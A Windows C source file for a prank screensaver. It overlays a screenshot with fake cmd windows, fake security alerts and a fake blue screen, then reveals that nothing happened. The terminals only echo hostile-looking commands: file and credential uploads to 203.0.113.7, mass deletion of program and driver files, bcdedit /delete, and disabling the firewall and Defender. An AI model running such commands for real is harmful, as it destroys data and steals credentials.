/*
 * FAKE-HACK-PRANK (Windows) - reiner Spass, veraendert NICHTS am Rechner.
 *
 * Funktionsweise wie der alte Bubbles-Bildschirmschoner:
 *   1. Beim Start wird EIN Schnappschuss des echten Bildschirms gemacht (nur im Speicher).
 *   2. Der Schnappschuss wird als Vollbild angezeigt -> sieht aus wie der normale Bildschirm
 *      mit den schon geoeffneten Dateien.
 *   3. Darauf oeffnen sich vier echte cmd-Fenster (hacken / hochladen / Programme
 *      loeschen / Dateien beschaedigen - nur echo-Zeilen) und viele Windows-Meldungsfenster.
 *   4. Am Ende: Bildschirm wird schwarz, dann Blue Screen im Win10-Look; die Aufloesung
 *      steht im unteren Textfeld mit eigenem Stoppcode PRANK_ERFOLGREICH_DURCHGEFUEHRT.
 *
 * Es werden KEINE Dateien gelesen/geloescht/geschrieben, kein Netzwerk, keine Registry,
 * kein Autostart. Der Schnappschuss liegt nur im Arbeitsspeicher und wird nie gespeichert.
 *
 * Notausgang: Esc (springt zur Aufloesung, nochmal Esc/Taste/Klick beendet).
 * Spaetestens nach ca. 150 Sekunden beendet sich das Programm von selbst.
 *
 * Bauen:  siehe build.sh
 */
#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdlib.h>
#include <wchar.h>

#ifndef MOD_NOREPEAT
#define MOD_NOREPEAT 0x4000
#endif
#ifndef CAPTUREBLT
#define CAPTUREBLT 0x40000000
#endif

static HWND g_main;
static HBITMAP g_snap;
static int g_w, g_h;
static volatile LONG g_stage = 0;   /* 0 Schnappschuss, 1 schwarz, 2 Blue Screen */
static volatile LONG g_skip = 0;
#define NTERM 4
static HANDLE g_cmd[NTERM];

static CRITICAL_SECTION g_cs;
static volatile LONG g_pct = 0;

#define MAXBOX 24
static HWND g_boxes[MAXBOX];
static int g_nbox = 0;

/* ---------- Meldungsfenster (echte Windows-MessageBox, frei positioniert) ---------- */
typedef struct { wchar_t t[96], m[320]; UINT flags; int x, y; int done; HHOOK hook; } BOX;
static DWORD g_tls = TLS_OUT_OF_INDEXES;

static LRESULT CALLBACK cbtProc(int code, WPARAM w, LPARAM l)
{
    BOX *b = (BOX *)TlsGetValue(g_tls);
    if (b && code == HCBT_ACTIVATE && !b->done) {
        HWND h = (HWND)w;
        b->done = 1;
        SetWindowPos(h, HWND_TOPMOST, b->x, b->y, 0, 0, SWP_NOSIZE | SWP_NOACTIVATE);
        EnterCriticalSection(&g_cs);
        if (g_nbox < MAXBOX) g_boxes[g_nbox++] = h;
        LeaveCriticalSection(&g_cs);
    }
    return CallNextHookEx(b ? b->hook : NULL, code, w, l);
}

static DWORD WINAPI boxThread(LPVOID p)
{
    BOX *b = (BOX *)p;
    TlsSetValue(g_tls, b);
    b->hook = SetWindowsHookExW(WH_CBT, cbtProc, NULL, GetCurrentThreadId());
    MessageBoxW(NULL, b->m, b->t, b->flags | MB_OK | MB_TOPMOST);
    if (b->hook) UnhookWindowsHookEx(b->hook);
    TlsSetValue(g_tls, NULL);
    free(b);
    return 0;
}

/* px/py = Mitte des Fensters in Prozent der Bildschirmgroesse */
static void box(const wchar_t *title, const wchar_t *msg, UINT icon, int px, int py)
{
    BOX *b = (BOX *)calloc(1, sizeof(BOX));
    if (!b) return;
    wcsncpy(b->t, title, 95);
    wcsncpy(b->m, msg, 319);
    b->flags = icon;
    b->x = g_w * px / 100 - 200; if (b->x < 0) b->x = 0;
    b->y = g_h * py / 100 - 80;  if (b->y < 0) b->y = 0;
    HANDLE th = CreateThread(NULL, 0, boxThread, b, 0, NULL);
    if (th) CloseHandle(th); else free(b);
}

static void closeBoxes(void)
{
    EnterCriticalSection(&g_cs);
    for (int i = 0; i < g_nbox; i++)
        if (IsWindow(g_boxes[i])) PostMessageW(g_boxes[i], WM_CLOSE, 0, 0);
    g_nbox = 0;
    LeaveCriticalSection(&g_cs);
}

/* ---------- Fake-Terminals (echte cmd-Fenster, zeigen nur echo-Zeilen) ---------- */
/* '^>' = Pfeil im echo, kurze Pausen ueber ping. Keine Dateien/Netzwerk/Registry betroffen. */
#define D " & ping -n 2 127.0.0.1 >nul & "
#define P "C:\\Windows\\System32^>"

static const wchar_t *TERM_HACK =
    L"cmd.exe /k \"title Administrator: Eingabeaufforderung & color 0A & cls & "
    L"echo " P "nmap -sS -p- -T4 192.168.0.1" D
    L"echo Starting Nmap 7.94 & echo Nmap scan report for 192.168.0.1" D
    L"echo PORT      STATE SERVICE & echo 135/tcp   open  msrpc & echo 139/tcp   open  netbios-ssn" D
    L"echo 445/tcp   open  microsoft-ds & echo 3389/tcp  open  ms-wbt-server" D
    L"echo Nmap done: 1 IP address (1 host up) scanned in 14.21 seconds" D
    L"echo " P "exploit.exe -t 192.168.0.1 -p 445 --payload shell_reverse_tcp" D
    L"echo [*] Starting reverse handler on 192.168.0.23:4444" D
    L"echo [*] Sending stage (201283 bytes) to 192.168.0.1" D
    L"echo [+] Command shell session 1 opened" D
    L"echo [+] Rechte erweitert: NT AUTHORITY\\SYSTEM" D
    L"echo " P "whoami /priv" D
    L"echo SeDebugPrivilege           Programme debuggen        Aktiviert" D
    L"echo SeBackupPrivilege          Dateien und Verz. sichern Aktiviert" D
    L"echo " P "net user svc_update Kennwort123! /add" D
    L"echo Der Befehl wurde erfolgreich ausgefuehrt." D
    L"echo " P "netsh advfirewall set allprofiles state off" D
    L"echo OK" D
    L"echo [+] Persistenz eingerichtet\"";

static const wchar_t *TERM_UPLOAD =
    L"cmd.exe /k \"title Administrator: Eingabeaufforderung - exfil & color 0B & cls & "
    L"echo " P "tar -cf beute.tar Dokumente Fotos Downloads" D
    L"echo Dokumente\\Bewerbung_final.docx & echo Dokumente\\Steuererklaerung_2025.pdf" D
    L"echo Fotos\\Urlaub_Fotos.zip" D
    L"echo " P "curl -T beute.tar ftp://203.0.113.7/eingang/" D
    L"echo   % Total    % Received % Xferd  Average Speed" D
    L"echo 100  842M    0     0  100  842M      0  3126k  0:04:31" D
    L"echo 226 Transfer complete." D
    L"echo " P "copy Login Data \\\\203.0.113.7\\eingang\\" D
    L"echo         1 Datei(en) kopiert." D
    L"echo " P "copy Passwoerter.txt \\\\203.0.113.7\\eingang\\" D
    L"echo         1 Datei(en) kopiert." D
    L"echo [!] Verbindung zu 203.0.113.7: 4 Dateien, 842,6 MB uebertragen" D
    L"echo " P "curl -T cookies.sqlite ftp://203.0.113.7/eingang/" D
    L"echo 226 Transfer complete.\"";

static const wchar_t *TERM_DELETE =
    L"cmd.exe /k \"title Administrator: Eingabeaufforderung - cleanup & color 0C & cls & "
    L"echo " P "taskkill /f /im MsMpEng.exe" D
    L"echo ERFOLGREICH: Der Prozess MsMpEng.exe mit PID 3412 wurde beendet." D
    L"echo " P "del /f /s /q C:\\Program Files\\*" D
    L"echo Geloescht: C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" D
    L"echo Geloescht: C:\\Program Files\\Mozilla Firefox\\firefox.exe" D
    L"echo Geloescht: C:\\Program Files\\VideoLAN\\VLC\\vlc.exe" D
    L"echo Geloescht: C:\\Program Files\\7-Zip\\7z.exe" D
    L"echo Zugriff verweigert: C:\\Program Files\\Steam\\steam.exe" D
    L"echo Geloescht: C:\\Program Files\\Steam\\steam.exe" D
    L"echo Geloescht: C:\\Program Files\\Discord\\Discord.exe" D
    L"echo Geloescht: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" D
    L"echo " P "del /f /s /q C:\\Program Files (x86)\\*" D
    L"echo Geloescht: C:\\Program Files (x86)\\Spotify\\Spotify.exe" D
    L"echo Geloescht: C:\\Program Files (x86)\\Zoom\\bin\\Zoom.exe" D
    L"echo " P "rd /s /q C:\\Windows\\System32\\drivers" D
    L"echo Geloescht: C:\\Windows\\System32\\drivers\\ntfs.sys" D
    L"echo Geloescht: C:\\Windows\\System32\\drivers\\tcpip.sys" D
    L"echo Geloescht: C:\\Windows\\System32\\drivers\\disk.sys\"";

static const wchar_t *TERM_CORRUPT =
    L"cmd.exe /k \"title Administrator: Eingabeaufforderung - corrupt & color 0E & cls & "
    L"echo " P "corrupt.exe --target C:\\Windows\\System32 --mode random --bytes 4096" D
    L"echo [*] Zielverzeichnis: C:\\Windows\\System32 (4 812 Dateien)" D
    L"echo Schreibe 4096 Byte in kernel32.dll ... OK" D
    L"echo Schreibe 4096 Byte in ntdll.dll ... OK" D
    L"echo Schreibe 4096 Byte in explorer.exe ... OK" D
    L"echo 0x0000: 4D 5A 90 00 03 00 00 00  -^> FF A3 1C 7E 00 9B D2 11" D
    L"echo [!] Sektor 0x0001A3F0: Pruefsummenfehler" D
    L"echo [!] Sektor 0x0001A3F1: Pruefsummenfehler" D
    L"echo " P "chkdsk C: /f" D
    L"echo Der Typ des Dateisystems ist NTFS." D
    L"echo Der Datentraeger enthaelt Fehler. Die Fehler konnten nicht behoben werden." D
    L"echo " P "bcdedit /delete {current} /f" D
    L"echo Der Vorgang wurde erfolgreich beendet." D
    L"echo " P "corrupt.exe --target C:\\Users\\Benutzer --mode random" D
    L"echo Beschaedige Bewerbung_final.docx ... OK" D
    L"echo Beschaedige Familie_Video.mp4 ... OK\"";
#undef P
#undef D

static void startTerm(int idx, const wchar_t *cmdline, int px, int py)
{
    wchar_t cl[4096];
    wcsncpy(cl, cmdline, 4095); cl[4095] = 0;
    STARTUPINFOW si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof si); ZeroMemory(&pi, sizeof pi);
    si.cb = sizeof si;
    si.dwFlags = STARTF_USEPOSITION | STARTF_USESIZE;
    si.dwX = g_w * px / 100; si.dwY = g_h * py / 100;
    si.dwXSize = g_w * 38 / 100; si.dwYSize = g_h * 36 / 100;
    if (CreateProcessW(NULL, cl, NULL, NULL, FALSE, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        g_cmd[idx] = pi.hProcess;
    }
}

static void killCmd(void)
{
    for (int i = 0; i < NTERM; i++)
        if (g_cmd[i]) { TerminateProcess(g_cmd[i], 0); CloseHandle(g_cmd[i]); g_cmd[i] = NULL; }
}

/* ---------- Zeichnen ---------- */
static void textBox(HDC dc, const wchar_t *s, RECT *r, int h, COLORREF c, int weight, const wchar_t *face, UINT fmt)
{
    HFONT f = CreateFontW(-h, 0, 0, 0, weight, 0, 0, 0, DEFAULT_CHARSET, 0, 0, CLEARTYPE_QUALITY, 0, face);
    HGDIOBJ o = SelectObject(dc, f);
    SetTextColor(dc, c); SetBkMode(dc, TRANSPARENT);
    DrawTextW(dc, s, -1, r, fmt | DT_NOPREFIX | DT_WORDBREAK);
    SelectObject(dc, o); DeleteObject(f);
}

/* Win10-Blue-Screen-Look. Die Aufloesung steht im unteren Textfeld, daneben ein dekorativer
 * Pseudo-QR-Code (kein echter QR, ohne Funktion). */
static void drawBsod(HDC dc)
{
    int w = g_w, h = g_h, x = w * 86 / 1000;
    HBRUSH bg = CreateSolidBrush(RGB(0, 120, 215));
    RECT all = { 0, 0, w, h }; FillRect(dc, &all, bg); DeleteObject(bg);
    COLORREF white = RGB(255, 255, 255);

    RECT r0 = { x, h * 6 / 100, x + w / 2, h * 36 / 100 };
    textBox(dc, L":(", &r0, h * 22 / 100, white, FW_LIGHT, L"Segoe UI", DT_LEFT | DT_SINGLELINE);
    RECT r1 = { x, h * 37 / 100, x + w * 62 / 100, h * 52 / 100 };
    textBox(dc, L"Auf Ihrem PC ist ein Problem aufgetreten, und der PC muss neu gestartet werden. "
                L"Wir sammeln nur einige Fehlerinformationen, und dann wird der Neustart f\u00fcr Sie ausgef\u00fchrt.",
            &r1, h * 34 / 1000, white, FW_LIGHT, L"Segoe UI", DT_LEFT);
    wchar_t pc[64]; wsprintfW(pc, L"%ld %% abgeschlossen", (long)g_pct);
    RECT r2 = { x, h * 56 / 100, x + w / 2, h * 62 / 100 };
    textBox(dc, pc, &r2, h * 34 / 1000, white, FW_LIGHT, L"Segoe UI", DT_LEFT | DT_SINGLELINE);

    /* dekorativer Pseudo-QR */
    int cell = h * 11 / 100 / 29; if (cell < 2) cell = 2;
    int qx = x, qy = h * 66 / 100, qs = cell * 29 + 8;
    HBRUSH wb = CreateSolidBrush(white), bb = CreateSolidBrush(RGB(0, 120, 215));
    RECT qr = { qx, qy, qx + qs, qy + qs }; FillRect(dc, &qr, wb);
    unsigned s = 12345u;
    for (int yy = 0; yy < 29; yy++) for (int xx = 0; xx < 29; xx++) {
        int inF = (xx < 8 && yy < 8) || (xx > 20 && yy < 8) || (xx < 8 && yy > 20);
        s = s * 1103515245u + 12345u;
        if (!inF && ((s >> 16) & 1)) {
            RECT c = { qx + 4 + xx * cell, qy + 4 + yy * cell, qx + 4 + (xx + 1) * cell, qy + 4 + (yy + 1) * cell };
            FillRect(dc, &c, bb);
        }
    }
    int fx[3] = { 0, 22, 0 }, fy[3] = { 0, 0, 22 };
    for (int i = 0; i < 3; i++) {
        RECT o = { qx + 4 + fx[i] * cell, qy + 4 + fy[i] * cell, qx + 4 + (fx[i] + 7) * cell, qy + 4 + (fy[i] + 7) * cell };
        FillRect(dc, &o, bb);
        RECT m = { o.left + cell, o.top + cell, o.right - cell, o.bottom - cell }; FillRect(dc, &m, wb);
        RECT n = { o.left + 2 * cell, o.top + 2 * cell, o.right - 2 * cell, o.bottom - 2 * cell }; FillRect(dc, &n, bb);
    }
    DeleteObject(wb); DeleteObject(bb);

    /* unteres Textfeld mit der Aufloesung */
    int tx = qx + qs + w * 14 / 1000;
    RECT r3 = { tx, qy - 2, tx + w * 52 / 100, qy + h * 9 / 100 };
    textBox(dc, L"Das war nur ein Prank! Dein PC ist v\u00f6llig in Ordnung \u2013 es wurde nichts gel\u00f6scht, "
                L"gelesen oder ver\u00e4ndert. Alle Fenster, Terminals und Meldungen eben waren nur Show.",
            &r3, h * 21 / 1000, white, FW_SEMIBOLD, L"Segoe UI", DT_LEFT);
    RECT r4 = { tx, qy + h * 9 / 100, tx + w * 52 / 100, qy + h * 15 / 100 };
    textBox(dc, L"Wenn du dich erschreckt hast, gib diese Informationen an den Prankster weiter. "
                L"Eine Taste beendet diesen Bildschirm.",
            &r4, h * 21 / 1000, white, FW_NORMAL, L"Segoe UI", DT_LEFT);
    RECT r5 = { tx, qy + h * 15 / 100, tx + w * 52 / 100, qy + h * 19 / 100 };
    textBox(dc, L"Stoppcode: PRANK_ERFOLGREICH_DURCHGEFUEHRT (0xFA4E0001)",
            &r5, h * 21 / 1000, white, FW_SEMIBOLD, L"Segoe UI", DT_LEFT);
}

static void paint(HDC hdc)
{
    HDC mem = CreateCompatibleDC(hdc);
    HBITMAP bmp = CreateCompatibleBitmap(hdc, g_w, g_h);
    HGDIOBJ old = SelectObject(mem, bmp);
    LONG st = g_stage;
    if (st == 0) {
        if (g_snap) {
            HDC s = CreateCompatibleDC(hdc);
            HGDIOBJ o2 = SelectObject(s, g_snap);
            BitBlt(mem, 0, 0, g_w, g_h, s, 0, 0, SRCCOPY);
            SelectObject(s, o2); DeleteDC(s);
        } else {
            RECT all = { 0, 0, g_w, g_h }; FillRect(mem, &all, (HBRUSH)GetStockObject(BLACK_BRUSH));
        }
    } else if (st == 1) {
        RECT all = { 0, 0, g_w, g_h }; FillRect(mem, &all, (HBRUSH)GetStockObject(BLACK_BRUSH));
    } else drawBsod(mem);
    BitBlt(hdc, 0, 0, g_w, g_h, mem, 0, 0, SRCCOPY);
    SelectObject(mem, old); DeleteObject(bmp); DeleteDC(mem);
}

/* ---------- Ablauf ---------- */
static int wait_ms(int ms)
{
    DWORD end = GetTickCount() + (DWORD)ms;
    while ((LONG)(GetTickCount() - end) < 0) {
        if (g_skip) return 0;
        Sleep(30);
    }
    return g_skip ? 0 : 1;
}
#define W(ms) do { if (!wait_ms(ms)) goto reveal; } while (0)

/* Ereignisse: ms nach Start der Hauptphase; kind 0 = Meldung, 1..4 = Terminal starten */
typedef struct { int ms, kind; const wchar_t *t, *m; UINT icon; int px, py; } EVT;
static const EVT EV[] = {
    {  1500, 1, 0, 0, 0, 13, 10 },
    {  9000, 0, L"Warnung !", L"Dein Computer wurde von einem Virus infiziert.", MB_ICONERROR, 38, 32 },
    {  9000, 2, 0, 0, 0, 47, 14 },
    { 15000, 0, L"Sicherheitswarnung", L"Ein nicht autorisierter Remotezugriff wurde auf diesem Computer erkannt.", MB_ICONWARNING, 62, 46 },
    { 17000, 3, 0, 0, 0, 20, 42 },
    { 20000, 0, L"Echtzeitschutz", L"Der Echtzeitschutz wurde deaktiviert. Ihr Computer ist nicht mehr gesch\u00fctzt.", MB_ICONWARNING, 25, 56 },
    { 24000, 4, 0, 0, 0, 52, 40 },
    { 25000, 0, L"Task-Manager", L"Der Task-Manager wurde vom Administrator deaktiviert.", MB_ICONERROR, 68, 24 },
    { 29000, 0, L"Fehler", L"Das Programm \"explorer.exe\" reagiert nicht mehr.", MB_ICONERROR, 45, 62 },
    { 33000, 0, L"Datentr\u00e4gerfehler", L"Der Datentr\u00e4ger C: kann nicht gelesen werden. Das Dateisystem ist besch\u00e4digt.", MB_ICONERROR, 30, 34 },
    { 37000, 0, L"Netzwerk", L"Die Verbindung zum Netzwerk wurde unterbrochen. Es wurde eine Verbindung zu 203.0.113.7 hergestellt.", MB_ICONWARNING, 64, 60 },
    { 41000, 0, L"Dokumente", L"Die Datei \"Bewerbung_final.docx\" kann nicht ge\u00f6ffnet werden, da sie besch\u00e4digt ist.", MB_ICONERROR, 34, 16 },
    { 45000, 0, L"Systemfehler", L"Die Datei C:\\Windows\\System32\\config\\SYSTEM ist besch\u00e4digt oder fehlt.", MB_ICONERROR, 55, 30 },
    { 49000, 0, L"Firewall", L"Die Firewall wurde deaktiviert. Ein unbekanntes Programm hat \u00c4nderungen vorgenommen.", MB_ICONWARNING, 24, 48 },
    { 52000, 0, L"Kritischer Fehler", L"Der Computer muss neu gestartet werden. Nicht gespeicherte Daten gehen verloren.", MB_ICONERROR, 48, 40 },
};

static DWORD WINAPI script(LPVOID u)
{
    (void)u;
    W(3000);
    DWORD t0 = GetTickCount();
    for (int i = 0; i < (int)(sizeof EV / sizeof EV[0]); i++) {
        int rest = EV[i].ms - (int)(GetTickCount() - t0);
        if (rest > 0) W(rest);
        if (EV[i].kind == 0) box(EV[i].t, EV[i].m, EV[i].icon, EV[i].px, EV[i].py);
        else if (EV[i].kind == 1) startTerm(0, TERM_HACK,    EV[i].px, EV[i].py);
        else if (EV[i].kind == 2) startTerm(1, TERM_UPLOAD,  EV[i].px, EV[i].py);
        else if (EV[i].kind == 3) startTerm(2, TERM_DELETE,  EV[i].px, EV[i].py);
        else                      startTerm(3, TERM_CORRUPT, EV[i].px, EV[i].py);
    }
    { int rest = 56000 - (int)(GetTickCount() - t0); if (rest > 0) W(rest); }

    /* Bildschirm wird schwarz, dann Blue Screen */
    closeBoxes(); killCmd();
    SetWindowPos(g_main, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    InterlockedExchange(&g_stage, 1);
    InvalidateRect(g_main, NULL, FALSE);
    W(1800);
    InterlockedExchange(&g_pct, 0);
    InterlockedExchange(&g_stage, 2);
    InvalidateRect(g_main, NULL, FALSE);
    SetForegroundWindow(g_main);
    {
        long p = 0;
        while (p < 100) {
            if (g_skip) break;
            Sleep(180 + (GetTickCount() % 450));
            p += 1 + (GetTickCount() % 5); if (p > 100) p = 100;
            InterlockedExchange(&g_pct, p);
            InvalidateRect(g_main, NULL, FALSE);
        }
    }
    goto done;

reveal:
    closeBoxes(); killCmd();
    SetWindowPos(g_main, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    InterlockedExchange(&g_pct, 100);
    InterlockedExchange(&g_stage, 2);
    InvalidateRect(g_main, NULL, FALSE);
    SetForegroundWindow(g_main);
done:
    InterlockedExchange(&g_pct, 100);
    InvalidateRect(g_main, NULL, FALSE);
    return 0;
}

/* ---------- Hauptfenster ---------- */
static void quit(void)
{
    killCmd();
    UnregisterHotKey(NULL, 1);
    ExitProcess(0);
}

static LRESULT CALLBACK wndProc(HWND h, UINT m, WPARAM w, LPARAM l)
{
    switch (m) {
    case WM_PAINT: { PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); paint(dc); EndPaint(h, &ps); return 0; }
    case WM_ERASEBKGND: return 1;
    case WM_TIMER: quit(); return 0;                         /* Sicherheits-Timeout */
    case WM_KEYDOWN: case WM_LBUTTONDOWN: case WM_RBUTTONDOWN:
        if (g_stage == 2) quit();
        if (m == WM_KEYDOWN && w == VK_ESCAPE) InterlockedExchange(&g_skip, 1);
        return 0;
    case WM_SETCURSOR: SetCursor(LoadCursor(NULL, IDC_ARROW)); return TRUE;
    }
    return DefWindowProcW(h, m, w, l);
}

int WINAPI wWinMain(HINSTANCE hi, HINSTANCE hp, LPWSTR cmd, int show)
{
    (void)hp; (void)show;
    /* Als Bildschirmschoner: /c = Einstellungen, /p = Vorschau */
    if (cmd && (wcsstr(cmd, L"/c") || wcsstr(cmd, L"/C"))) {
        MessageBoxW(NULL, L"Dieser Bildschirmschoner hat keine Einstellungen.\nEs ist ein harmloser Prank.", L"Fake-Hack-Prank", MB_OK | MB_ICONINFORMATION);
        return 0;
    }
    if (cmd && (wcsstr(cmd, L"/p") || wcsstr(cmd, L"/P"))) return 0;

    InitializeCriticalSection(&g_cs);
    g_tls = TlsAlloc();
    SetProcessDPIAware();
    g_w = GetSystemMetrics(SM_CXSCREEN);
    g_h = GetSystemMetrics(SM_CYSCREEN);

    /* Schnappschuss des echten Bildschirms - nur im Arbeitsspeicher */
    HDC scr = GetDC(NULL);
    HDC mem = CreateCompatibleDC(scr);
    g_snap = CreateCompatibleBitmap(scr, g_w, g_h);
    if (g_snap) {
        HGDIOBJ o = SelectObject(mem, g_snap);
        BitBlt(mem, 0, 0, g_w, g_h, scr, 0, 0, SRCCOPY | CAPTUREBLT);
        SelectObject(mem, o);
    }
    DeleteDC(mem); ReleaseDC(NULL, scr);

    WNDCLASSW wc; ZeroMemory(&wc, sizeof wc);
    wc.lpfnWndProc = wndProc; wc.hInstance = hi; wc.lpszClassName = L"FakeHackPrank";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    RegisterClassW(&wc);
    g_main = CreateWindowExW(WS_EX_TOOLWINDOW, wc.lpszClassName, L"", WS_POPUP,
                             0, 0, g_w, g_h, NULL, NULL, hi, NULL);
    ShowWindow(g_main, SW_SHOW);
    SetForegroundWindow(g_main);
    UpdateWindow(g_main);

    RegisterHotKey(NULL, 1, MOD_NOREPEAT, VK_ESCAPE);        /* Notausgang */
    SetTimer(g_main, 1, 150000, NULL);                       /* Sicherheits-Timeout */
    HANDLE th = CreateThread(NULL, 0, script, NULL, 0, NULL);
    if (th) CloseHandle(th);

    MSG msg;
    while (GetMessageW(&msg, NULL, 0, 0) > 0) {
        if (msg.message == WM_HOTKEY) {
            if (g_stage == 2) quit();
            InterlockedExchange(&g_skip, 1);                 /* -> springt zur Aufloesung */
            continue;
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    quit();
    return 0;
}
